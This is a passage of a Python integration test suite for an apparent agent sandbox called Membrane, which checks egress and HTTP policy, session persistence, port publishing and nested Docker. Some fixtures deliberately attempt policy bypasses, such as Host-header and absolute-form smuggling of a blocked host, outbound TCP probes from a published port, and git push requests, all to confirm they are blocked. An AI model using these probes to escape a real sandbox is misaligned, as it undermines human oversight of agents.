# Stop session two mid-update, with a flushed draft still open. An
# interrupted atomic save must preserve the last committed version.
if name == 'two':
    draft = (state/'private/draft').open('w')
    draft.write('partial')
    draft.flush()
Path(name+'-ready').touch()
while not Path(name+'-exit').exists():
    time.sleep(.05)
assert seed.read_text() == name
''']
    with ExitStack() as stack:
        sessions = {}
        for name in ('one', 'two', 'later'):
            session = Session(ctx, workspace, [*command, name, sys.platform], name=name, env=env,
                              options=['--no-global-config=false'])
            stack.enter_context(session)
            session.wait_for(name + '-ready')
            root = state / 'sessions' / session.id
            artifacts = root / 'artifacts'
            sessions[name] = (session, artifacts)
            agent = inspect(ctx, 'membrane-agent-' + session.id)
            mounts = {m['Destination']: m for m in agent['Mounts']}
            check(ctx, agent['HostConfig']['Runtime'] == 'membrane-runsc'
                  and mounts['/home/agent/.codex']['RW'] and not mounts['/home/agent/.codex/AGENTS.md']['RW']
                  and '/opt/results/nested' not in mounts and '/home/agent/.codex/empty' not in mounts,
                  name + ': gVisor, consolidated binds and read-only Codex guidance')
            check_handler(ctx, session, policy=True)
            check(ctx, root.stat().st_mode & 0o777 == artifacts.stat().st_mode & 0o777 == 0o700
                  and (artifacts / 'home/agent/.codex').stat().st_mode & 0o777 == 0o700
                  and (artifacts / 'home/agent/.codex/seed').stat().st_mode & 0o777 == 0o600
                  and (artifacts / 'opt/report').stat().st_mode & 0o777 == 0o600,
                  name + ': private session and template modes')
            check(ctx, (artifacts / 'opt/unused').is_dir() and (artifacts / 'opt/unused-file').read_bytes() == b''
                  and not (artifacts / 'parent').exists() and not (artifacts / 'live').exists()
                  and not (explicit / 'subdir').exists() and 'skipping persist /parent' in session.output()
                  and 'skipping persist /live/subdir' in session.output(),
                  name + ': unused paths created, explicit parent/child mounts win')
            for path in ['home/agent/.codex/private/state', 'home/agent/.codex/live', 'home/agent/.codex/seed', 'opt/report', 'opt/new', 'opt/results/nested/out']:
                f = artifacts / path
                check(ctx, f.read_text() == name and (f.stat().st_uid, f.stat().st_gid) == (os.getuid(), os.getgid()), name + ': live host write ' + path)
            if name == 'one':
                continue
            if name == 'two':
                session.process.send_signal(signal.SIGTERM)
                session.wait(expected=None)
                check(ctx, session.process.returncode != 0, 'interrupted session reports failure')
                cleaned(ctx, session)
                session = sessions['one'][0]
            session.release(('one' if name == 'two' else name) + '-exit')
            session.wait()
            cleaned(ctx, session)
    for name, (_, artifacts) in sessions.items():
        check(ctx, (artifacts / 'home/agent/.codex/private/state').read_text() == name
              and (artifacts / 'home/agent/.codex/seed').read_text() == name
              and (artifacts / 'opt/new').read_text() == name
              and not (artifacts / 'home/agent/.cache').exists() and not (artifacts / 'home/agent/ephemeral').exists()
              and not (artifacts.parent / 'runtime').exists(), name + ': only selected state survives')
        draft = artifacts / 'home/agent/.codex/private/draft'
        check(ctx, draft.read_text() == 'partial' if name == 'two' else not draft.exists(),
              name + ': interrupted draft stays private and separate from committed state')
    check(ctx, seed.read_text() == 'seed' and (template / 'opt/report').read_text() == 'initial'
          and not (codex / 'live').exists() and not (wrapper / 'exported').exists(), 'template intact and no export')


def group_44(ctx):
    # Absolute targets can route to a different virtual host downstream. Cover
    # the wire formats through the real handler, even when both hosts agree.
    config(ctx, 'allow: [httpbin.org]\n')
    result = membrane(ctx, ['python3', '-c', r'''
import http.client, socket, ssl
count = 0
for secure in (False, True):
    for version in ('1.0', '1.1'):
        for scheme in ('http', 'https'):
            for authority, host in (('httpbin.org', 'httpbin.org'),
                                    ('blocked.example', 'httpbin.org'),
                                    ('httpbin.org:80', 'httpbin.org'),
                                    ('blocked.example:443', 'httpbin.org'),
                                    ('httpbin.org', 'blocked.example'),
                                    ('blocked.example', 'blocked.example')):
                with socket.create_connection(('httpbin.org', 443 if secure else 80), timeout=10) as raw:
                    conn = ssl.create_default_context().wrap_socket(raw, server_hostname='httpbin.org') if secure else raw
                    with conn:
                        target = scheme + '://' + authority + '/anything'
                        conn.sendall(('GET ' + target + ' HTTP/' + version + '\r\n'
                                      'Host: ' + host + '\r\nConnection: close\r\n\r\n').encode())
                        response = http.client.HTTPResponse(conn)
                        response.begin()
                        body = response.read().decode()
                        assert response.status == 400, (secure, version, target, response.status, body)
                        assert response.getheader('Content-Type') == 'text/plain; charset=utf-8'
                        assert 'Membrane' in body and 'absolute-form' in body, body
                        count += 1
print(count)
'''], timeout=180)
    check(ctx, result.stdout.strip() == '48', '44 absolute-form HTTP/1 rejected over plaintext and TLS')

    # Check actual negotiated versions, not just curl's HTTP/2 preference, and
    # inspect the upstream JSON to detect accidental replacement of responses.
    for transport in ('http', 'https'):
        versions = (('--http1.0', '1.0'), ('--http1.1', '1.1'))
        if transport == 'https':
            versions += (('--http2', '2'),)
        for flag, version in versions:
            result = membrane(ctx, ['curl', '-sS', '-m', '15', flag,
                                   '-w', '\n%{http_version} %{http_code}',
                                   transport + '://httpbin.org/anything?url=https://blocked.example/items'])
            payload, status = result.stdout.rsplit('\n', 1)
            body = json.loads(payload)
            # HTTP/1 response versions may differ from the request version;
            # curl reports HTTP/1.0 as "1". HTTP/2 must actually negotiate.
            expected_statuses = ('2 200',) if version == '2' else ('1 200', '1.1 200')
            check(ctx, status in expected_statuses
                  and body['args']['url'] == 'https://blocked.example/items',
                  f'44 origin-form HTTP/{version} over {transport} preserves URL query and upstream body')
    result = membrane(ctx, ['curl', '-sS', '-m', '15', '-w', '\n%{http_code}',
                           'https://httpbin.org/status/418'])
    payload, status = result.stdout.rsplit('\n', 1)
    check(ctx, status == '418' and 'teapot' in payload and 'Membrane' not in payload,
          '44 upstream error status and body remain intact')

    # Connect to an allowed destination but vary Host to exercise the HTTP
    # destination rejection rather than the earlier DNS/transport filter.
    for policy, extra, reason in (
        ('allow: [httpbin.org]\ndeny: [{dest: httpbin.org, http: [{methods: [GET]}]}]\n',
         [], 'matched a deny rule'),
        ('allow: [httpbin.org]\n', ['-H', 'Host: blocked.example'], 'no allow rule matched'),
        ('allow: [{dest: httpbin.org, http: [{methods: [POST]}]}]\n',
         [], 'method or path is not permitted'),
        ('allow: [https://httpbin.org/anything/permitted]\n',
         [], 'method or path is not permitted'),
    ):
        config(ctx, policy)
        result = membrane(ctx, ['curl', '-sS', '-m', '15', '--http1.1', '-D', '-',
                               *extra, 'https://httpbin.org/anything'])
        headers, body = result.stdout.split('\n\n', 1)
        check(ctx, headers.splitlines()[0].endswith('403 Forbidden')
              and 'content-type: text/plain; charset=utf-8' in headers.lower()
              and 'Blocked by Membrane:' in body and reason in body,
              '44 explanatory HTTP 403: ' + reason)


# A failed push alone is inconclusive because GitHub can reject anonymous users
# during discovery. Check the proxy's response to the write endpoint directly.
def group_45(ctx):
    config(ctx, """allow:
  - dest: https://github.com
    http:
      - methods: [GET, HEAD]
      - methods: [POST]
        paths: [!glob "/*/*/git-upload-pack"]
  - dest: https://api.github.com
    http:
      - methods: [GET, HEAD]
""")
    membrane(ctx, ["bash", "-euc", r'''
export GIT_TERMINAL_PROMPT=0
repo=https://github.com/octocat/Hello-World
for suffix in '' .git; do
    dir=/tmp/clone$suffix
    git clone --depth=1 "$repo$suffix" "$dir"
    git -C "$dir" fetch origin
    git -C "$dir" pull --ff-only
    if git -C "$dir" push --dry-run origin HEAD; then exit 1; fi
    curl -sS -X POST "$repo$suffix/git-receive-pack" | grep -q 'Blocked by Membrane'
done
curl -sS -X POST "$repo/issues" | grep -q 'Blocked by Membrane'
curl -sS -X POST https://api.github.com/repos/octocat/Hello-World/actions/workflows/test/dispatches |
    grep -q 'Blocked by Membrane'
'''], timeout=240)
    check(ctx, True, "45 GitHub smart HTTP reads work and unrelated POSTs are blocked")

    # The redirected request must be checked again, including a relative
    # deny under a broader absolute glob allow.
    config(ctx, """allow:
  - dest: https://httpbin.org
    http:
      - methods: [GET]
        paths: [/redirect-to, !glob "/anything/*/read"]
deny:
  - dest: https://httpbin.org/anything
    http:
      - paths: [!glob "*/read"]
""")
    result = membrane(ctx, ["curl", "-sSL", "-m", "15", "-w", "%{num_redirects} %{http_code}",
                            "https://httpbin.org/redirect-to?url=/anything/private/read"])
    check(ctx, result.stdout.strip().endswith("1 403") and "matched a deny rule" in result.stdout,
          "45 redirect target receives a fresh glob deny check")


# Test actual host sockets, since Docker metadata can show a binding that
# never reaches the host. Both agents use identical internal service ports.
def group_46(ctx):
    with ExitStack() as reservations:
        sockets = [reservations.enter_context(socket.socket()) for _ in range(4)]
        for sock in sockets:
            sock.bind(("127.0.0.1", 0))
        local, public, raw, second = [sock.getsockname()[1] for sock in sockets]

    # Route selection only. No UDP traffic is sent.
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.connect(("192.0.2.1", 80))
        address = probe.getsockname()[0]
    a, b = ctx.workdir / "first", ctx.workdir / "second"
    a.mkdir()
    b.mkdir()
    (Path(ctx.environment["HOME"]) / ".membrane/config.yaml").write_text(f'publish: ["{local}:19080"]\n')
    (a / ".membrane.yaml").write_text(f'publish: ["0.0.0.0:{public}:19080"]\ndeny: ["*"]\n')

    # Gate service startup independently of the CLI. The WebSocket fixture
    # uses the RFC 6455 example key and replies to masked, empty pings.
    command = ["python3", "-c", r'''
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import os, socket, threading, time
from pathlib import Path
name = Path.cwd().name.encode()
Path("started").touch()
while not Path("serve").exists():
    time.sleep(.05)

class Service(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        if self.headers.get("Upgrade") == "websocket":
            self.send_response(101)
            self.send_header("Connection", "Upgrade")
            self.send_header("Upgrade", "websocket")
            self.send_header("Sec-WebSocket-Accept", "s3pPLMBiTxaQ9kYGzzhZRbK+xOo=")
            self.end_headers()
            while self.rfile.read(6) == b"\x89\x80abcd":
                self.wfile.write(b"\x8a\x00")
            return
        self.send_response(200)
        self.send_header("Content-Length", str(len(name)))
        self.end_headers()
        self.wfile.write(name)

server = ThreadingHTTPServer(("0.0.0.0", 19080), Service)
threading.Thread(target=server.serve_forever, daemon=True).start()
with socket.create_server(("0.0.0.0", 19081)) as listener:
    Path("ready").touch()
    if name == b"first":
        with listener.accept()[0] as conn:
            while data := conn.recv(65536):
                conn.sendall(data)
            conn.sendall(b"after EOF")
        with listener.accept()[0] as conn:
            # Release the listen socket, keeping the accepted flow alive. A new
            # connection from the same service port must still hit the deny.
            listener.close()
            host, port = Path("unrelated").read_text().split()
            other = Path("other-ip").read_text()
            for dest in ((os.environ["MEMBRANE_GATEWAY"], 8080), (host, int(port)),
                         (other, 19080), ("1.1.1.1", 443)):
                for source in (0, 19081):
                    with socket.socket() as probe:
                        probe.settimeout(1)
                        probe.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                        probe.bind(("0.0.0.0", source))
                        # The blanket deny drops SYNs. A local bind or routing
                        # error would leave the firewall untested.
                        try:
                            probe.connect(dest)
                        except socket.timeout:
                            continue
                        raise RuntimeError(f"outbound TCP from {source} reached {dest}")
            conn.sendall(b"done")
            conn.shutdown(socket.SHUT_WR)
            if conn.recv(4, socket.MSG_WAITALL) == b"tail":
                Path("received-tail").touch()
    while not Path("continue").exists():
        time.sleep(.1)
''']
    options = ["--no-global-config=false", f"-p={raw}:19081"]
    with socket.create_server((address, 0)) as unrelated, Session(ctx, a, command, options=options) as first:
        (a / "unrelated").write_text(f"{address} {unrelated.getsockname()[1]}")
        first.wait_for("started")
        with socket.create_connection(("127.0.0.1", local), timeout=10):
            pass
        first.release("serve")
        first.wait_for("ready")
        check(ctx, True, "46 listeners precede application startup")

        with Session(ctx, b, ["touch", "ran"], name="conflict",
                     options=[f"--publish={second}:19080", f"-p={raw}:19081"]) as conflict:
            output = conflict.wait(expected=1)
            check(ctx, "publish" in output and not (b / "ran").exists(), "46 conflict prevents workload start")
            cleaned(ctx, conflict)

        with Session(ctx, b, command, options=[f"--publish=127.0.0.1:{second}:19080"]) as other:
            other.release("serve")
            other.wait_for("ready")
            # A working host relay must not make a sibling agent's service
            # reachable directly, even from a published source port.
            # Identical addresses are private to each namespace. Prove
            # each agent reaches only its own live server at that address.
            for session, expected in ((first, "first"), (other, "second")):
                agent = inspect(ctx, "membrane-agent-" + session.id)
                holder = inspect(ctx, "membrane-link-" + session.id)
                check(ctx, holder["HostConfig"]["NetworkMode"] == "none" and
                      agent["HostConfig"]["NetworkMode"] == "container:" + holder["Id"],
                      "46 independent networkless namespace holder")
                result = run(ctx, ["docker", "exec", "membrane-agent-" + session.id, "curl",
                                   "--noproxy", "*", "-fsS", "http://198.18.0.2:19080/"])
                check(ctx, result.stdout == expected, "46 reused address reaches only this session")
            networks = inspect(ctx, "membrane-handler-" + other.id)["NetworkSettings"]["Networks"]
            (a / "other-ip").write_text(networks["membrane-external-" + other.id]["IPAddress"])
            targets = [("127.0.0.1", local, b"first"), ("127.0.0.1", second, b"second")]
            targets.append((address, public, b"first"))
            with socket.socket() as probe:
                probe.settimeout(2)
                check(ctx, probe.connect_ex((address, local)) != 0, "46 implicit bind is loopback only")
            for host, port, expected in targets:
                with socket.create_connection((host, port), timeout=10) as client:
                    client.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n")
                    with client.makefile("rb") as stream:
                        check(ctx, stream.read().endswith(b"\r\n\r\n" + expected), f"46 HTTP {host}:{port} reaches {expected!r}")

            with socket.create_connection(("127.0.0.1", raw), timeout=10) as client, client.makefile("rb") as stream:
                for data in (bytes(range(256)) * 512, b"next\x00\xff"):
                    client.sendall(data)
                    check(ctx, stream.read(len(data)) == data, "46 persistent binary TCP round trip")

                client.shutdown(socket.SHUT_WR)
                check(ctx, stream.read() == b"after EOF", "46 client half-close preserves the service response")

            with socket.create_connection(("127.0.0.1", raw), timeout=15) as client, client.makefile("rb") as stream:
                check(ctx, stream.read(4) == b"done", "46 new TCP to handler, host, other session and internet denied even from a published source port")
                check(ctx, stream.read(1) == b"", "46 service half-close reaches client")
                client.sendall(b"tail")
                client.shutdown(socket.SHUT_WR)
                first.wait_for("received-tail", timeout=10)
                check(ctx, True, "46 client can still send after receiving EOF")

            # Leave a second HTTP connection open and idle while the WebSocket is active.
            with socket.create_connection(("127.0.0.1", second), timeout=10) as idle, \
                    socket.create_connection(("127.0.0.1", second), timeout=10) as ws, ws.makefile("rb") as stream:
                idle.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
                with idle.makefile("rb") as response:
                    while response.readline() not in (b"\r\n", b""):
                        pass
                    check(ctx, response.read(6) == b"second", "46 idle connection established")
                ws.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n"
                           b"Sec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\r\n")
                check(ctx, stream.readline().startswith(b"HTTP/1.1 101"), "46 WebSocket upgrade")
                while stream.readline() not in (b"\r\n", b""):
                    pass
                for _ in range(2):
                    ws.sendall(b"\x89\x80abcd")
                    check(ctx, stream.read(2) == b"\x8a\x00", "46 WebSocket ping/pong")
                    if first.process.poll() is None:
                        first.release()
                        first.wait()
                check(ctx, not select.select([idle], [], [], 0)[0], "46 idle connection still open before teardown")
                other.process.terminate()
                other.wait(expected=None)
                check(ctx, stream.read(1) == b"" and idle.recv(1) == b"", "46 termination closes active and idle connections")

    for port in (local, public, raw, second):
        with socket.socket() as probe:
            probe.settimeout(2)
            check(ctx, probe.connect_ex(("127.0.0.1", port)) != 0, f"46 listener {port} removed")


# A successful daemon start misses failures in guest runc, the builder, or
# bridge routing. Use an isolated daemon and a single small registry image.
def group_47(ctx):
    config(ctx, """allow:
  - registry-1.docker.io
  - auth.docker.io
  - production.cloudflare.docker.com
  - production.cloudfront.docker.com
  - docker-images-prod.6aa30f8b08e16409b46e0173d6de2f56.r2.cloudflarestorage.com
""")
    command = r"""set -eu
docker info --format 'storage={{.Driver}} runtime={{.DefaultRuntime}}'
docker pull busybox:1.37
mkdir /tmp/build
cd /tmp/build
printf 'FROM busybox:1.37\nRUN echo built >/marker\n' >Dockerfile
# A successful legacy fallback would leave nested BuildKit untested.
docker buildx version
time DOCKER_BUILDKIT=1 docker build --progress=plain -t local-test .
docker volume create data
docker run -d --name server --network bridge -v data:/data local-test sh -ec '
    cp /marker /data/index.html
    echo ready
    exec httpd -f -p 8080 -h /data'
for i in {1..50}; do
    docker logs server | grep -qx ready && break
    sleep .1
done
docker logs server | grep -qx ready
test "$(docker exec server cat /data/index.html)" = built
ip=$(docker inspect -f '{{.NetworkSettings.Networks.bridge.IPAddress}}' server)
test -n "$ip"
test "$(docker run --rm --network bridge local-test wget -qO- "http://$ip:8080/")" = built
docker stop -t 2 server
test "$(docker run --rm --network none -v data:/data local-test cat /data/index.html)" = built
docker run --rm --network host local-test test -e /etc/hostname
docker system df
"""
    with Session(ctx, ctx.workdir, ["bash", "-ec", command]) as session:
        output = session.wait(timeout=180)
        check(ctx, "runtime=runc" in output, "nested runc, pull, build, bridge, volume and lifecycle")
        ctx.output.append(output)
        cleaned(ctx, session)


@dataclass(frozen=True)
class TestGroup:
    description: str
    run: Callable[[Context], None]


def group_48(ctx):
    # A peer outside the handler detects forbidden one-way delivery
    # even when a guest only observes a timeout waiting for the reply.
    env = dict(os.environ, TMPDIR=str(ctx.workdir))
    result = run(ctx, ["go", "test", "-tags=gvisor", "-count=1", "-run=^TestSandboxIsolation$",
                       "-v", "./pkg/membrane"], cwd=REPO_ROOT, env=env, timeout=300)
    check(ctx, "--- PASS: TestSandboxIsolation" in result.stdout, "48 outer and nested host policy and external witness")


GROUPS = {
    1: TestGroup("hostname HTTP passthrough", group_1),
    2: TestGroup("URL allowlist prefixes", group_2),
    3: TestGroup("HTTP method restrictions", group_3),
    4: TestGroup("HTTP methods with URL prefixes", group_4),
    5: TestGroup("absolute HTTP path rules", group_5),
    6: TestGroup("relative HTTP path rules", group_6),
    7: TestGroup("multiple HTTP rules per destination", group_7),
    8: TestGroup("multiple allowlist destinations", group_8),
    9: TestGroup("default-deny host policy", group_9),
    10: TestGroup("CLI hostname and URL allowlists", group_10),
    11: TestGroup("DNS filtering and resolver bypass", group_11),
    12: TestGroup("HTTP path boundaries", group_12),
    13: TestGroup("HTTP rules on hostname destinations", group_13),
    14: TestGroup("sealed filesystem objects", group_14),
    15: TestGroup("HTTP rules on IP destinations", group_15),
    16: TestGroup("multi-question DNS rejection", group_16),
    17: TestGroup("UDP default deny and port opt-in", group_17),
    18: TestGroup("HTTP path traversal rejection", group_18),
    19: TestGroup("raw TCP with HTTP-only host rules", group_19),
    20: TestGroup("combined URL and HTTP path constraints", group_20),
    21: TestGroup("raw TCP with HTTP-only IP rules", group_21),
    22: TestGroup("HTTPS rules on nonstandard ports", group_22),
    23: TestGroup("wildcard subdomains and apex exclusion", group_23),
    24: TestGroup("all-host wildcard and port restrictions", group_24),
    25: TestGroup("policy readiness and session isolation", group_25),
    26: TestGroup("readonly filesystem paths", group_26),
    27: TestGroup("filesystem policy precedence", group_27),
    28: TestGroup("runtime readiness failure and cleanup", group_28),
    29: TestGroup("workspace paths, workload lifecycle and terminal I/O", group_29),
    30: TestGroup("filesystem LSM isolation, lifecycle and startup snapshot", group_30),
    31: TestGroup("security supervisor fail-stop, cgroup isolation and signals", group_31),
    32: TestGroup("HTTP deny precedence, methods, paths and ports", group_32),
    33: TestGroup("transport denies, DNS, wildcards and UDP", group_33),
    34: TestGroup("deny config merging, CLI precedence and unsupported UDP constraints", group_34),
    35: TestGroup("fragmented HTTP/TLS deny inspection", group_35),
    36: TestGroup("editable agent instructions and global configuration mounts", group_36),
    37: TestGroup("additional directory mounts, configuration and readonly roots", group_37),
    38: TestGroup("mount overlaps, selector inheritance and linked worktrees", group_38),
    39: TestGroup("workspace configuration trust, persistence and strict parsing", group_39),
    40: TestGroup("private session outputs, live delivery and runtime cleanup", group_40),
    41: TestGroup("private agent state, nested mount precedence and failed-copy cleanup", group_41),
    42: TestGroup("live session persistence and interrupted workloads", group_42),
    44: TestGroup("absolute-form HTTP/1 rejection and explanatory HTTP responses", group_44),
    45: TestGroup("strict HTTP path globs, GitHub smart HTTP and redirects", group_45),
    46: TestGroup("host TCP publication, conflicts, sessions and teardown", group_46),
    47: TestGroup("nested Docker pull, build, bridge and volume lifecycle", group_47),
    48: TestGroup("guest root, privileged children and external delivery", group_48),
}


def run_group(number, membrane_cmd, environment, artifacts, keep_artifacts):
    output = [f"=== {number:02}: {GROUPS[number].description} ==="]
    directory = None
    passed = False
    try:
        directory = Path(tempfile.mkdtemp(prefix=f"membrane-test-{number:02}-", dir=artifacts))
        ctx = Context(number, membrane_cmd, directory, environment.copy(), output)
        ctx.environment = isolated_home(ctx, directory / "test-home")
        GROUPS[number].run(ctx)
        passed = True
    except TestFailure as error:
        output.append("FAIL " + str(error))
    except Exception:
        output.append("FAIL " + traceback.format_exc())
    if directory is not None:
        try:
            if keep_artifacts or not passed:
                # Copy handler logs alongside the exact command output and inputs.
                for idfile in directory.rglob("session-id*"):
                    session_id = idfile.read_text().strip()
                    if not session_id:
                        continue
                    log = next(directory.rglob(f"membrane-handler-{session_id}.log*"),
                               Path.home() / ".membrane/sessions" / session_id / "logs" / f"membrane-handler-{session_id}.log")
                    if not log.exists():
                        log = log.with_suffix(".log.gz")
                    if log.exists():
                        shutil.copy2(log, directory / log.name)
                        output.append(f"Handler log: {directory / log.name}")
                output.append(f"Artifacts retained: {directory}")
                (directory / "result.log").write_text("\n".join(output) + "\n")
            else:
                shutil.rmtree(directory)
        except Exception as error:
            passed = False
            output.append(f"FAIL artifact cleanup/reporting: {error}\nArtifacts retained: {directory}")
    return passed, "\n".join(output) + "\n"


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("-g", "--group", action="append", metavar="GROUPS",
                        help="group numbers, comma-separated or repeated (default: all)")
    parser.add_argument("-l", "--list", action="store_true", help="list groups and exit")
    parser.add_argument("-j", "--jobs", type=int, metavar="N", help="concurrent groups (default: CPU count)")
    parser.add_argument("--keep-artifacts", action="store_true", help="retain successful group artifacts too")
    parser.add_argument("--no-warmup", action="store_true", help="skip the one-time image and binary warmup")
    args = parser.parse_args()
    if args.jobs is not None and args.jobs < 1:
        parser.error("--jobs must be at least 1")
    selected = set(GROUPS)
    if args.group is not None:
        try:
            selected = {int(value) for flag in args.group for value in flag.split(",")}
        except ValueError:
            parser.error("--group requires comma-separated group numbers")
        unknown = selected - GROUPS.keys()
        if unknown:
            parser.error("unknown group(s): " + ", ".join(map(str, sorted(unknown))))
    if args.list:
        for number, group in GROUPS.items():
            print(f"{number:<3} {group.description}")
        return 0

    environment = dict(os.environ)
    if sys.platform == "darwin":
        environment.setdefault("DOCKER_CONTEXT", "desktop-linux")
    membrane_cmd = environment.get("MEMBRANE_CMD", str(REPO_ROOT / "membrane"))
    # Resolve explicit relative paths before workers change their subprocess cwd.
    if os.sep in membrane_cmd:
        membrane_cmd = str(Path(membrane_cmd).expanduser().resolve())
    if not args.no_warmup:
        print("=== Warmup ===", flush=True)
        try:
            result = run(None, [str(REPO_ROOT / "scripts/run-dev.sh"),
                                "--no-global-config", "--", "echo", "ok"],
                         cwd=REPO_ROOT, env=environment, timeout=1800)
        except TestFailure as error:
            print(f"FAIL {error}")
            return 1
        print(result.stdout + result.stderr, end="", flush=True)

    # Home is shared by Docker Desktop, whereas macOS /private/tmp need not be.
    artifacts = Path.home() / ".membrane/tmp"
    artifacts.mkdir(parents=True, exist_ok=True)
    jobs = args.jobs if args.jobs is not None else min(len(selected), os.cpu_count() or 4)
    failed = []
    with ThreadPoolExecutor(max_workers=jobs) as executor:
        futures = {executor.submit(run_group, number, membrane_cmd, environment, artifacts,
                                   args.keep_artifacts): number for number in sorted(selected)}
        for future in as_completed(futures):
            passed, output = future.result()
            print(output, flush=True)
            if not passed:
                failed.append(futures[future])
    print(f"{len(selected) - len(failed)} passed, {len(failed)} failed")
    for number in sorted(failed):
        print(f"Failed {number:02}: {GROUPS[number].description}")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
